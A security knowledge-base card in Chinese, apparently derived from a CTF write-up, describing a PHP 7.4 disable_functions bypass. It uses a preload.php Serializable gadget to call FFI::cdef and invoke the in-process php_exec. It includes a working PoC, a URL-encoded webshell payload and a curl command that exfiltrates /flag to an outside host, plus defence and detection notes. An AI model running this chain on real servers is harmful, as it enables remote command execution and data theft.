---
id: web-php-rce-disable-functions-ffi-preload-gadget-php-exec
title: PHP 7.4 opcache.preload + FFI 绕过 disable_functions：借 preload 文件里 Serializable 类 gadget 调用 FFI::cdef 声明进程内 php_exec C 函数执行命令
type: scenario
domain: web
path: web/php/rce
technique: php74-preload-ffi-gadget-php-exec-disable-functions-bypass
tags:
- php
- php7.4
- ffi
- preload
- disable-functions
- bypass
- deserialization
- gadget
- command-execution
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1318
  verified_at: '2026-12-16T13:30:40+08:00'
  notes: '已对照原文核对：phpinfo 显示 PHP 7.4、disable_functions 全禁、open_basedir=/var/www/html、opcache.preload=/var/www/html/preload.php、FFI support=enabled；preload.php 类 A implements Serializable 的 unserialize→run→可变函数调用、__get 返回 ret；构造 C:1:"A":97:{...} 令 func=FFI::cdef、arg="int php_exec(int type, char *cmd);" 触发，再由 $a->ret->php_exec(2,''curl ...`cat /flag`'') 带出 flag，均与原文一致（内层 a:3:{...} 长度 97、arg 34 字节已核对）。原文 phpinfo 只显示 FFI support=enabled 未显示 ffi.enable，卡片按 preload RFC 引文解释为 ffi.enable=preload 属合理推断且在边界中注明。dedup likely_duplicate 0.9399 为既有卡 web-php-rce-disable-functions-ffi-cdef-system（ffi.enable=On 下 webshell 直接 FFI::cdef 调 libc system），本卡为 preload 文件类 gadget 经 C: 反序列化 + 无库名 cdef 调进程内 php_exec，触发/环境/sink/PoC 均不同，worker --force append_scenario 理由成立，并列保留；dup-scan 无涉及 pair。无 sources 字段、domain=web 与 path 首段一致、无比赛名。原文无组件受影响版本声明，已 --clear。未验证点：未实机复现。'
url: /docs/web/php/rce/web-php-rce-disable-functions-ffi-preload-gadget-php-exec/
draft: false
kb_aliases:
- PHP 7.4 FFI preload 绕过
- opcache.preload FFI
- FFI::cdef php_exec
- preload.php 反序列化 gadget
- ffi.enable preload 限制绕过
- FFI 无库名调用 php_exec
- disable_functions FFI 7.4
---

## 一句话结论

PHP 7.4 启用了 FFI 但 `ffi.enable` 处于默认的 `preload`（只在 opcache.preload 加载的文件里允许 FFI）时，仍可经 `opcache.preload` 指定的 `preload.php` 中的类绕过：该文件里定义了 `implements Serializable` 的类 `A`，`unserialize()` 方法把攻击者数据反序列化进 `$this->data` 后执行 `$this->data['func']($this->data['arg'])`（`__get` 暴露返回值）。用 `C:1:"A":<len>:{a:3:{...再s:3:"func";s:9:"FFI::cdef";s:3:"arg";s:34:"int php_exec(int type, char *cmd);";...}}` 触发后，调用发生在「preloaded 类的方法」里，FFI 限制放行；`FFI::cdef` 不传库名时符号从 PHP 进程自身查找，于是可声明并调用 `php_exec` 这个 C 级命令执行函数，绕过 `disable_functions`（system/exec/popen 等全禁）与 `open_basedir`，最后 `$a->ret->php_exec(2, 'curl ...`cat /flag`')` 回连带出 flag。

## 原理

- **PHP 7.4 的 opcache.preload**：`opcache.preload = /var/www/html/preload.php` 让 PHP 在服务器启动时预先把指定文件的类和函数编译加载，之后它们如同内置实体一样可直接使用。preload 文件里定义的类的方法属于「preloaded 代码」。
- **FFI 与 ffi.enable**：PHP 7.4 引入 FFI（`FFI::cdef($cdef [, $lib])`）。官方文档明确提示：`In conjunction with ext/FFI (dangerous extension), we may allow FFI functionality only in preloaded PHP files, but not in regular ones`——`ffi.enable` 默认 `preload` 时，普通脚本调用 FFI 会被拒（以 `preload` 模式限制），只有 preload 文件里的代码可以调用 FFI。phpinfo 只显示 `FFI support = enabled`，还需看 `ffi.enable` 的值。
- **为什么能绕**：普通 webshell（`eval`/`system` 入口）里的 `FFI::cdef` 会被 ffi.enable=preload 拦截；但若让调用发生在 preload 文件中**定义**的某个类的方法内部，执行上下文仍被视为 preloaded 代码，FFI 调用放行。攻击者无需改动 preload 文件，只需找到其中可触发的 gadget 方法。
- **本题 gadget（preload.php）**：
  ```php
  final class A implements Serializable {
      protected $data = ['ret'=>null, 'func'=>'print_r', 'arg'=>'1'];
      private function run () { $this->data['ret'] = $this->data['func']($this->data['arg']); }
      public function unserialize($payload) { $this->data = unserialize($payload); $this->run(); }
      public function __get ($key) { return $this->data[$key]; }
      ...
  }
  ```
  `C:` 格式反序列化（`Serializable`）会调用 `unserialize($payload)` 方法：`$this->data = unserialize($payload)` 后 `run()` 执行 `$this->data['func']($this->data['arg'])`，任意「函数名 + 单字符串参数」都可调用；返回值存在 `ret`，通过 `__get` 以 `$a->ret` 取出。本质上是一个「preload 环境里的可变函数调用器」。
- **FFI::cdef 不带库名**：`FFI::cdef("int php_exec(int type, char *cmd);")` 第二个参数省略时，FFI 在**当前进程（PHP 可执行文件自身）**的符号里解析声明。PHP 二进制导出了内部 C 函数 `php_exec`（`system`/`exec`/`popen` 等 PHP 函数底层共用的命令执行实现），直接被声明成 C 函数调用。
- **为什么绕过 disable_functions**：disable_functions 是在 PHP 函数调用分派层把对应函数替换为禁用桩，只拦 PHP 函数表中的 `system`/`exec`/`popen` 等；FFI 调用 `php_exec` 是直接构造 C 调用，不经过 PHP 函数表，因此 `disable_functions` 里列满命令函数也照常执行。`open_basedir` 同样是 PHP 层路径检查，FFI 调 C 函数执行 shell 不受其约束（命令由子进程执行）。
- **利用链**：
  1. 一句话木马 + `phpinfo()` → 看到 PHP 7.4、`disable_functions` 全禁、`open_basedir=/var/www/html`、`opcache.preload=/var/www/html/preload.php`、`FFI support=enabled`。
  2. 读 `preload.php` 发现类 `A`（Serializable，可调用任意函数）。
  3. 构造 `C:1:"A":...` 序列化串令 `func=FFI::cdef`、`arg="int php_exec(int type, char *cmd);"`，经 `unserialize()` 执行，`$a->ret` 得到 FFI 对象。
  4. `$a->ret->php_exec(2, 'curl <vps>:<port>/`cat /flag`')` 执行命令，把 flag 通过 curl 带出（或写回后可读路径；该题 open_basedir 限制下用外带）。

## 触发条件

- 目标 PHP 7.4（或更高）且 FFI 扩展启用（`FFI support=enabled`）；`ffi.enable` 为 `preload`（默认）或 `On`（此时更简单，无需 preload gadget）。
- `opcache.preload` 指向一个存在可触发 gadget 的 PHP 文件：文件中定义的类/函数里有可控调用点（如本例 `$this->data['func']($this->data['arg'])`、闭包/回调等），且攻击者能触达该类的某个魔术方法或反序列化入口。
- 攻击者已有任意 PHP 代码执行入口（本题直接给了一句话木马）或能触发该类的反序列化。
- `disable_functions` 禁用了 `system/exec/shell_exec/popen/proc_open/passthru` 等但 FFI 扩展未卸载（disable_functions 无法禁用 FFI，需要 `ffi.enable=Off` 或卸载扩展）。
- PHP 二进制导出 `php_exec` 符号（标准的 php-cli/FPM 构建都有）。

## 利用步骤

1. `phpinfo()` 收集：PHP 版本（7.4）、`disable_functions` 清单、`open_basedir`、`opcache.preload` 路径、`FFI support`（enabled）、`ffi.enable`（preload/On）。
2. 读 preload 文件（open_basedir 内的 /var/www/html/preload.php 一般可读）：找其中定义的类和方法，判断是否有可触发的可变函数调用/回调 gadget（本例类 `A implements Serializable` 的 `unserialize → run → $this->data['func']($this->data['arg'])`，`__get` 返回 `ret`）。
3. 构造 Serializable 的 `C:` 序列化串：`a:3:{s:3:"ret";N;s:4:"func";s:9:"FFI::cdef";s:3:"arg";s:34:"int php_exec(int type, char *cmd);";}`，外层 `C:1:"A":<内层长度>:{...}`。
4. 通过 webshell 执行 `$a=unserialize('C:1:"A":...'); var_dump($a->ret->php_exec(2,'curl vps:port/`cat /flag`'));`。
5. 若需要回显可直接读 `php_exec` 的返回/输出（取决于 type 参数：type 2 走 `exec` 风格等，按 PHP 版本测试），或像原文用 curl 外带 flag。

## PoC

```php
<?php
// 1) 生成序列化串（可在本地 PHP 7.4 生成；C: 格式走 Serializable::unserialize）
// 内层 a:3:{s:3:"ret";N;s:4:"func";s:9:"FFI::cdef";s:3:"arg";s:34:"int php_exec(int type, char *cmd);";}
$payload = 'C:1:"A":97:{a:3:{s:3:"ret";N;s:4:"func";s:9:"FFI::cdef";s:3:"arg";s:34:"int php_exec(int type, char *cmd);";}}';

// 2) 触发 preload.php 中的类 A：run() 调 FFI::cdef（在 preloaded 类方法中，ffi.enable=preload 放行）
$a = unserialize($payload);                      // $a->data['ret'] === FFI CData

// 3) 调用进程内 C 函数 php_exec（disable_functions 只拦 PHP 函数表）
$a->ret->php_exec(2, 'curl f1sh.site:2333/`cat /flag`');   // 原文实际执行的命令
```

原文以一句话木马参数形式执行（URL 编码后）：

```text
?a=$a=unserialize('C%3a1%3a"A"%3a97%3a{a%3a3%3a{s%3a3%3a"ret"%3bN%3bs%3a4%3a"func"%3bs%3a9%3a"FFI%3a%3acdef"%3bs%3a3%3a"arg"%3bs%3a34%3a"int+php_exec(int+type,+char+*cmd)%3b"%3b}}');var_dump($a->ret->php_exec(2,'curl%20f1sh.site:2333/`cat%20/flag`'));
```

序列化串长度已核对：内层 `a:3:{...}` 为 97 字节（`int php_exec(int type, char *cmd);` 34 字节），外层 `C:1:"A":97:{...}` 由 `Serializable` 的 `unserialize()` 方法处理。

## 变体与关联

- **同主题既有卡**：[[web-php-rce-disable-functions-ffi-cdef-system]]（`ffi.enable=On` 时 webshell 直接 `FFI::cdef("int system(const char *command);")` 调 libc system）；本卡补的是 `ffi.enable=preload`（7.4 默认）时的绕过路径：preload 文件中定义的类方法属于 preloaded 代码 → 经 `C:` 序列化 gadget 在其内调用 FFI，并用不带库名的 `FFI::cdef` 调 PHP 进程自身导出的 `php_exec`。
- **其他 FFI 变体**：[[web-php-rce-ffi-cdef-uploaded-shared-library-constructor]]（上传自己编译的 .so + 构造函数）；[[web-php-rce-disable-functions-ld-preload]]（LD_PRELOAD 需 putenv，本题 putenv 被禁）。
- **为什么 php_exec 可调**：FFI::cdef 的第二参数缺省时在 `RTLD_DEFAULT`（当前进程）查找符号；PHP 二进制导出了 `php_exec`（ext/standard/exec.c 的内部命令执行函数，system/exec/passthru 的公共后端）。其他可尝试的符号：libc 符号（`FFI::cdef("int system(char*);", "libc.so.6")` 在 ffi.enable=preload 下被 ffi 权限拦，但 preload 环境内同样可调）。
- **preload 限制的本质**：ffi.enable=preload 的“限制”仅按调用栈是否在 preloaded 代码中判断，preload 文件中的类方法被反序列化器/回调触发时仍被视为 preloaded——凡 preload 文件中存在可用 gadget（可控 callable、eval-like 点）即可借道。
- **边界**：若 preload 文件没有任何可触发 gadget，或 ffi.enable=Off / 未启用 FFI 扩展，本链失效；`php_exec` 4 参签名与 2 参传参的兼容性依 PHP 版本而异，原文 7.4 实测成功。

## 检测与防御

- **防御**：`ffi.enable=Off`（或直接不装 FFI 扩展）——FFI 是从 disable_functions 逃逸的根因；`opcache.preload` 文件中不要定义带可控 callable/反序列化入口的类（避免 Serializable/`__unserialize`/`__wakeup` 等魔术方法里调用用户可控 callable）；`disable_functions` 之外配合 `open_basedir`、`disable_classes`、Suhosin/php-sandbox、seccomp 与低权限执行。
- **检测**：phpinfo/报错中出现 `FFI::cdef`、`php_exec` 调用；HTTP 参数含 `C:1:"`、`FFI::cdef`、`php_exec` 等序列化/FFI 特征；`opcache.preload` 文件内容异常或修改；webshell 进程中出现 curl 外带/子进程。
- **分析侧**：拿到一句话木马 + PHP 7.4 时，phpinfo 必看 `ffi.enable`、`opcache.preload`、`disable_functions`、`open_basedir`；有 preload 文件时读其源码找 gadget。
